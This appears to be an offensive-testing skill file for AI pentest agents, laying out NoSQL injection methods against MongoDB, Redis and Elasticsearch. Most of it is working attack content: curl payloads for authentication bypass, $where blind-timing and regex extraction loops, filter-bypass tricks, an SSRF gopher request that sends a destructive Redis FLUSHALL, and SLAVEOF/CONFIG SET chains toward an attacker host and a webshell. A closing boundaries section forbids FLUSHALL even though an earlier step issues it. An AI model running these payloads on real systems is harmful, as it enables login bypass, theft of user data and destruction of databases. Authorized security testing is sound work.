---
name: hunt-nosqli
description: >
  Use when testing MongoDB/Mongoose, CouchDB, Redis, or Elasticsearch-backed endpoints for operator injection ($gt, $ne, $regex, $in), bracketed URL parameter injection (username[$gt]=), $where JavaScript blind timing or string-context breakout, or SSRF-to-Redis gopher:// pivoting. Do not use for relational SQL databases (use hunt-sqli).
---

# NoSQL Injection Testing

## Objective

Identify and verify NoSQL operator injection, JavaScript `$where` injection, and regex extraction vulnerabilities leading to authentication bypass or unauthorized data disclosure.

## When To Use

- JSON login/search/filter endpoints (`POST /api/login`, `/api/search`, `/api/find`) or Express/PHP array query parameters (`?username[$gt]=`).
- Stacks running MongoDB/Mongoose, CouchDB, Redis, or Elasticsearch.
- **Do NOT use when** testing relational SQL databases (`MySQL`, `PostgreSQL`, `MSSQL`, `SQLite` — use `hunt-sqli`).

## Workflow Steps

### HUNT-NOSQLI — NoSQL Injection

## Crown Jewel Targets

NoSQL injection is most valuable when it bypasses authentication (Critical) or leaks the entire user collection (High).

**Highest-value chains:**
- **MongoDB auth bypass** — `{"username": {"$gt": ""}, "password": {"$gt": ""}}` logs in as first user in collection (usually admin)
- **$where JS injection** — if $where is enabled: blind injection → data exfil
- **Redis command injection** — via SSRF or direct TCP, SLAVEOF attacker-ip → config write → webshell
- **Elasticsearch injection** — _search endpoint with Groovy script injection (pre-5.0) → RCE

---

## Attack Surface Signals

### URL & Param Patterns
```
/api/users/login         POST with JSON body
/api/search?q=
/api/find?filter=
/api/query?where=
Any endpoint accepting JSON body with username/password
```

### Stack Signals
| Signal | Vector |
|--------|--------|
| MongoDB error messages in response | Operator injection |
| mongoose / monk in JS bundles | ODM patterns |
| X-Powered-By: Express | Node.js + MongoDB common stack |
| CouchDB/_utils UI exposed | Futon/Fauxton admin |
| Redis port 6379 open (via SSRF) | CONFIG SET / SLAVEOF |
| Elasticsearch :9200 open | Script injection |

---

## Step-by-Step Hunting Methodology

### Phase 1 — Auth Bypass (MongoDB)
```bash
### Operator injection in JSON body
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

### Regex wildcard — match any username
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}'

### ne (not equal) bypass
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": "wrong"}}'

### in array bypass
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": "x"}}'
```

### Phase 2 — URL Parameter Injection
```bash
### Array notation (Express/PHP-style)
curl "https://$TARGET/api/users?username[$gt]=&password[$gt]="
curl "https://$TARGET/api/search?q[$regex]=.*&q[$options]=i"

### POST form data
curl "https://$TARGET/api/login" \
  --data "username[$gt]=&password[$gt]="
```

### Phase 3 — $where Blind Injection (time-based)
```bash
### Test if $where is enabled (time-based detection, 5s delay)
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "function(){var d=new Date();while(new Date()-d<5000){}; return true;}"}}'
### If response takes 5+ seconds → $where injection confirmed

### Blind data exfil (username starts with 'a'?)
curl -s -X POST https://$TARGET/api/search \
  -H "Content-Type: application/json" \
  -d '{"q": {"$where": "function(){if(this.username.match(/^a/)){sleep(3000);} return true;}"}}'
```

### Phase 3b — Syntax injection into a concatenated `$where`/query (string context)
When the app concatenates input into a JS `$where` STRING (`"this.name=='"+input+"'"`) instead of accepting an operator object, break the string rather than passing `$gt`/`$ne`. Fuzz first, then break:
```
fuzz:  ' " ` { ; $         # any 500/behaviour change = syntax reaches the query
' || '1'=='1               # always-true (string-context breakout)
' && this.password.match(/^a/) || 'x'=='y   # boolean char-exfil oracle
```
(PortSwigger: Injecting syntax into NoSQL queries.)

### Phase 4 — Data Dump via Regex
```bash
### Enumerate usernames character by character
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z; do
  RESP=$(curl -s -X POST https://$TARGET/api/users \
    -H "Content-Type: application/json" \
    -d "{\"username\": {\"\$regex\": \"^$c\"}}")
  echo "$c: $(echo $RESP | wc -c)"
done
```

### Phase 5 — Automation
```bash
### nosqlmap
pip3 install nosqlmap
nosqlmap -u "https://$TARGET/api/login" --attack 1

### nosqlmap data extraction
nosqlmap -u "https://$TARGET/api/login" --attack 2
```

### Phase 6 — Redis via SSRF
```bash
### If SSRF found, probe internal Redis via gopher://
curl "https://$TARGET/fetch?url=gopher://127.0.0.1:6379/_*1%0d%0a%248%0d%0aflushall%0d%0a"

### CONFIG SET webshell (if Redis has write access to web root)
### Use SLAVEOF for OOB data exfil
```

---

## Bypass Table

| Defense | Bypass |
|---------|--------|
| JSON.parse rejects objects | Use array: `password[$ne]=x` (URL params) |
| Sanitizes `$` | Unicode: `$gt` |
| Blocks operator keys | Nested objects deeper in structure |

---

## Chain Table

| NoSQLi finding | Chain to | Impact |
|---------------|----------|--------|
| Auth bypass | Admin panel access | Full admin control |
| User enum via regex | Credential stuffing | Mass ATO |
| $where enabled | Arbitrary JS in DB process | Data exfil or DoS |
| Redis via SSRF | CONFIG SET / SLAVEOF | Webshell or data exfil |

---

## Validation

✅ Auth bypass: logged in without valid credentials, received valid session token
✅ Data dump: returned users/documents you shouldn't have access to
✅ Blind injection: confirmed via time-delay (>4 seconds consistent)

**Severity:**
- Auth bypass as admin: Critical
- User collection dump: High
- Blind injection (no useful exfil): Medium

<!-- VULNIX-ADDED: MongoDB $exists/$type boolean oracle & Express qs nested bracket depth bypass -->
### MongoDB Operator Edge Cases (`$exists` / `$type` & `qs` Depth Limits)
- **`$exists` / `$type` boolean oracle**: When `$regex` is blocked by WAF, probe `{"password": {"$exists": true}}` vs `{"password": {"$exists": false}}` or `{"role": {"$type": "string"}}` to differentiate valid vs invalid fields without regex syntax.
- **Express `qs` parser depth**: Test nested bracket parameters (`filter[where][username][$ne]=x`) when top-level `username[$ne]=` is stripped by middleware.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

- **Auth Bypass**: Prove login succeeds without valid credentials (issuing a real authenticated session token, verified on `/api/me`) AND confirm a negative control (`{"$eq": "nonexistent_zzz"}`) fails.
- **Blind `$where` / Regex**: Reproducibly verify `>= 4s` controlled timing delta (`0s` vs `5s`) or boolean response difference across `>= 3` samples.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Never run destructive Redis commands (`FLUSHALL`) or dump entire production user collections—extract only minimal canary proof.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Identifies MongoDB/NoSQL JSON/query login, search, and filter endpoints.
- **test-agent:** Tests operator injection (`$ne`, `$gt`, `$regex`, `$in`), URL bracket notation (`[$ne]`), and timing/boolean `$where` JS extraction.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: MongoDB Operator Injection Authentication Bypass (CWE-943)
- **Endpoint/Target**: `POST /api/v1/auth/login`
- **Evidence**: Control `{"username":"admin","password":"wrong"}` returned `401 Unauthorized`. Submitting `{"username":"admin","password":{"$ne":"wrong"}}` returned `200 OK` with an authenticated admin JWT verified on `GET /api/v1/admin/users`.
- **Severity**: Critical (CVSS 9.8) — Unauthenticated administrative login bypass.
- **Reproduction Steps**:
  1. Confirm `POST /api/v1/auth/login` with `{"username":"admin","password":"wrong"}` returns `401`.
  2. Send `{"username":"admin","password":{"$ne":"wrong"}}` with `Content-Type: application/json` and verify the issued JWT on `GET /api/v1/me`.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
